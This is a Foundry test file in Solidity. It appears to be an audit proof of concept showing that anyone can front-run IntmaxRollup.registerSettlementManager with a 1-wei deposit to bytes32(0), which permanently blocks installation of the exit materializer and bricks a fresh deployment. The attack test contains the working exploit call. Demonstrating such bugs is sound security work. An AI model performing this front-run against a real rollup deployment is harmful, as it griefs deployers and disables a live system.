// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {Test} from "forge-std/Test.sol";
import {IntmaxRollup} from "../src/IntmaxRollup.sol";
import {CloseFundingMaterializer} from "../src/CloseFundingMaterializer.sol";
import {IPinnedMleVerifierV2} from "../src/IPinnedMleVerifierV2.sol";
import {MockPinnedMleVerifierV2} from "./helpers/MockPinnedMleVerifierV2.sol";

/// @notice Minimal real-interface manager stub exposing `closeFundingMaterializer()` and
///         the getters checked by `CloseFundingMaterializer.bindManager`.
contract DepositFrontrunMinimalManager {
    address public immutable closeFundingMaterializer;
    address public immutable registry;
    bytes4 public immutable channelId;

    constructor(address materializer_, address registry_, bytes4 channelId_) {
        closeFundingMaterializer = materializer_;
        registry = registry_;
        channelId = channelId_;
    }
}

/// @notice PoC demonstrating that any unprivileged attacker can front-run
///         `IntmaxRollup.registerSettlementManager()` with a 1-wei `deposit()`
///         to permanently brick exit-materializer installation on a newly deployed rollup.
contract L1DepositFrontrunBricksMaterializerTest is Test {
    address internal deployer = makeAddr("deployer");
    address internal attacker = makeAddr("attacker");
    address internal treasury = makeAddr("treasury");

    IntmaxRollup internal rollup;
    CloseFundingMaterializer internal materializer;
    DepositFrontrunMinimalManager internal manager;

    function setUp() public {
        vm.deal(attacker, 1 ether);

        vm.startPrank(deployer);
        MockPinnedMleVerifierV2 validityV = new MockPinnedMleVerifierV2(block.chainid);
        MockPinnedMleVerifierV2 withdrawV = new MockPinnedMleVerifierV2(block.chainid);
        MockPinnedMleVerifierV2 backingV = new MockPinnedMleVerifierV2(block.chainid);
        MockPinnedMleVerifierV2 lateInV = new MockPinnedMleVerifierV2(block.chainid);
        MockPinnedMleVerifierV2 lateDepV = new MockPinnedMleVerifierV2(block.chainid);

        // Tx 1: Deploy unmodified IntmaxRollup (matches Deploy / DeployWalletSettlement multi-tx flow).
        rollup = new IntmaxRollup(
            treasury,
            IPinnedMleVerifierV2(address(validityV)),
            IPinnedMleVerifierV2(address(withdrawV)),
            bytes32(uint256(1)),
            1 ether,
            0.1 ether
        );

        // Tx 2: Deploy unmodified CloseFundingMaterializer pinning `rollup`.
        materializer = new CloseFundingMaterializer(
            rollup,
            IPinnedMleVerifierV2(address(backingV)),
            IPinnedMleVerifierV2(address(lateInV)),
            IPinnedMleVerifierV2(address(lateDepV))
        );

        // Tx 3: Register channel 1.
        bytes32[] memory pkGs = new bytes32[](2);
        pkGs[0] = bytes32(uint256(1));
        pkGs[1] = bytes32(uint256(2));
        bytes32[] memory pkBs = new bytes32[](2);
        pkBs[0] = bytes32(uint256(3));
        pkBs[1] = bytes32(uint256(4));
        bytes32[] memory regevs = new bytes32[](2);
        regevs[0] = bytes32(uint256(5));
        regevs[1] = bytes32(uint256(6));
        address[] memory recips = new address[](2);
        recips[0] = makeAddr("member0");
        recips[1] = makeAddr("member1");
        rollup.registerChannel(1, 0, 0, pkGs, pkBs, regevs, recips);

        // Tx 4: Deploy manager stub pointing at `materializer` and `rollup`.
        manager = new DepositFrontrunMinimalManager(address(materializer), address(rollup), bytes4(uint32(1)));
        vm.stopPrank();
    }

    /// @dev Baseline: without the front-run, `registerSettlementManager` installs the materializer.
    function test_baseline_registerSettlementManagerSucceeds() public {
        vm.prank(deployer);
        rollup.registerSettlementManager(address(manager));

        assertEq(rollup.channelExitMaterializer(), address(materializer));
        assertEq(materializer.managerOfChannel(1), address(manager));
    }

    /// @dev Attack: an unprivileged attacker calls `deposit{value: 1 wei}` to an unspendable
    ///      recipient `bytes32(0)` before `registerSettlementManager` lands.
    ///      `totalEscrowed` becomes 1 permanently, and `registerSettlementManager` reverts forever
    ///      with `InvalidChannelExitManager()`, bricking the rollup deployment.
    function test_attack_oneWeiDepositFrontrunBricksMaterializerInstallation() public {
        // Attacker front-runs `registerSettlementManager` with a 1-wei deposit to bytes32(0).
        vm.prank(attacker);
        rollup.deposit{value: 1}(bytes32(0), 0, 1, bytes32(0));

        assertEq(rollup.totalEscrowed(), 1);
        assertEq(rollup.channelExitMaterializer(), address(0));

        // Deployer's `registerSettlementManager` now permanently reverts.
        vm.prank(deployer);
        vm.expectRevert(IntmaxRollup.InvalidChannelExitManager.selector);
        rollup.registerSettlementManager(address(manager));

        // Materializer remains permanently uninstalled; no real channel manager can ever bind.
        assertEq(rollup.channelExitMaterializer(), address(0));
    }
}
